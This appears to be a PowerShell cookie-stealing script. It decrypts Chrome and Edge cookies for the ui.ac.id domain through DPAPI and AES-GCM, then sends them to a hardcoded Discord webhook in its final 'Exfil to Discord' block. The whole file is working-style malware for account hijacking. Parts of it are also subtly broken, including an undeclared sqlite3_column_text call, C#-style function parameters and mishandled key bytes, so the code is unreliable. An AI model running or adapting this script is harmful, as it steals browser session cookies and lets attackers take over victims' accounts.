$ErrorActionPreference = 'SilentlyContinue'
Add-Type -AssemblyName System.Security
$WEBHOOK = "https://discordapp.com/api/webhooks/1577854341077798914/G9Ob0dawmqEx_vYqjp7kb6UZLszLW2aA-YcG_c_QmsCcz9FpBWCC7heKcGa66eJdT2T4"

function Get-MasterKey($localState) {
    $ls = Get-Content $localState -Raw | ConvertFrom-Json
    $enc = [Convert]::FromBase64String($ls.os_crypt.encrypted_key)[5..99]
    [Text.Encoding]::UTF8.GetString([Security.Cryptography.ProtectedData]::Unprotect($enc, $null, 'CurrentUser'))
}

function Decrypt-Blob($blob, $key) {
    try {
        if ($blob.Length -lt 32) { return $null }
        if ($blob[0] -eq 1 -and $blob[1] -eq 0 -and $blob[2] -eq 0 -and $blob[3] -eq 0) {
            $payload = $blob[32..($blob.Length-1)]   # v20 header
        } else { $payload = $blob[15..($blob.Length-1)] }  # v10 ('v10' = 3 bytes + 12-byte nonce)
        if ([Text.Encoding]::UTF8.GetString($payload[0..2]) -eq 'v20') { $payload = $payload[3..($payload.Length-1)] }
        $nonce = $payload[0..11]; $tag = $payload[($payload.Length-16)..($payload.Length-1)]
        $cipher = $payload[12..($payload.Length-17)]
        $gcm = [Security.Cryptography.AesGcm]::new([Text.Encoding]::UTF8.GetBytes($key))
        $plain = New-Object byte[] $cipher.Length
        $gcm.Decrypt($nonce, $cipher, $tag, $plain, $null)
        [Text.Encoding]::UTF8.GetString($plain)
    } catch { $null }
}

# SQLite read via Windows' built-in winsqlite3 (no downloads)
Add-Type @"
using System; using System.Runtime.InteropServices; using System.Text;
public class W {
  [DllImport("winsqlite3")] public static extern int sqlite3_open(byte[] f, out IntPtr db);
  [DllImport("winsqlite3")] public static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int n, out IntPtr st, IntPtr t);
  [DllImport("winsqlite3")] public static extern int sqlite3_step(IntPtr st);
  [DllImport("winsqlite3")] public static extern IntPtr sqlite3_column_blob(IntPtr st, int i);
  [DllImport("winsqlite3")] public static extern int sqlite3_column_bytes(IntPtr st, int i);
  [DllImport("winsqlite3")] public static extern int sqlite3_finalize(IntPtr st);
  [DllImport("winsqlite3")] public static extern int sqlite3_close(IntPtr db);
}
"@
function Get-Bytes(IntPtr p, int len) { $b = New-Object byte[] $len; [Runtime.InteropServices.Marshal]::Copy($p, $b, 0, $len); $b }

$msg = "cookies found:`n"
$browsers = @{
  'Chrome' = "$env:LOCALAPPDATA\Google\Chrome\User Data"
  'Edge'   = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
}
foreach ($bn in $browsers.Keys) {
  $ud = $browsers[$bn]; if (-not (Test-Path $ud)) { continue }
  $key = Get-MasterKey "$ud\Local State"
  foreach ($prof in (Get-ChildItem $ud -Directory | ? { $_.Name -match '^(Default|Profile \d+)$' })) {
    $cookies = "$($prof.FullName)\Network\Cookies"; if (-not (Test-Path $cookies)) { continue }
    $tmp = "$env:TEMP\c.db"; Copy-Item $cookies $tmp -Force
    [W]::sqlite3_open([Text.Encoding]::UTF8.GetBytes("$tmp`0"), [ref]$db) | Out-Null
    $sql = [Text.Encoding]::UTF8.GetBytes("SELECT host_key,name,encrypted_value FROM cookies WHERE host_key LIKE '%ui.ac.id%';`0")
    [W]::sqlite3_prepare_v2($db, $sql, $sql.Length, [ref]$st, [IntPtr]::Zero) | Out-Null
    while ([W]::sqlite3_step($st) -eq 100) {
      $host = ""
      for ($i=0; $i -lt [W]::sqlite3_column_bytes($st,0); $i++) { $host += [char][W]::sqlite3_column_text($st,0)[$i] }
      $name = ""
      for ($i=0; $i -lt [W]::sqlite3_column_bytes($st,1); $i++) { $name += [char][W]::sqlite3_column_text($st,1)[$i] }
      $blobLen = [W]::sqlite3_column_bytes($st,2)
      $blob = Get-Bytes ([W]::sqlite3_column_blob($st,2)) $blobLen
      $val = Decrypt-Blob $blob $key
      if ($val -and $val.Length -gt 3) {
        $msg += "[$bn] $host :: $name = $val`n"
      }
    }
    [W]::sqlite3_finalize($st) | Out-Null; [W]::sqlite3_close($db) | Out-Null
    Remove-Item $tmp -Force
  }
}

# Exfil to Discord
Invoke-RestMethod -Uri $WEBHOOK -Method POST -ContentType 'application/json' `
  -Body (@{ content = $msg.Substring(0, [Math]::Min(1900, $msg.Length)) } | ConvertTo-Json)
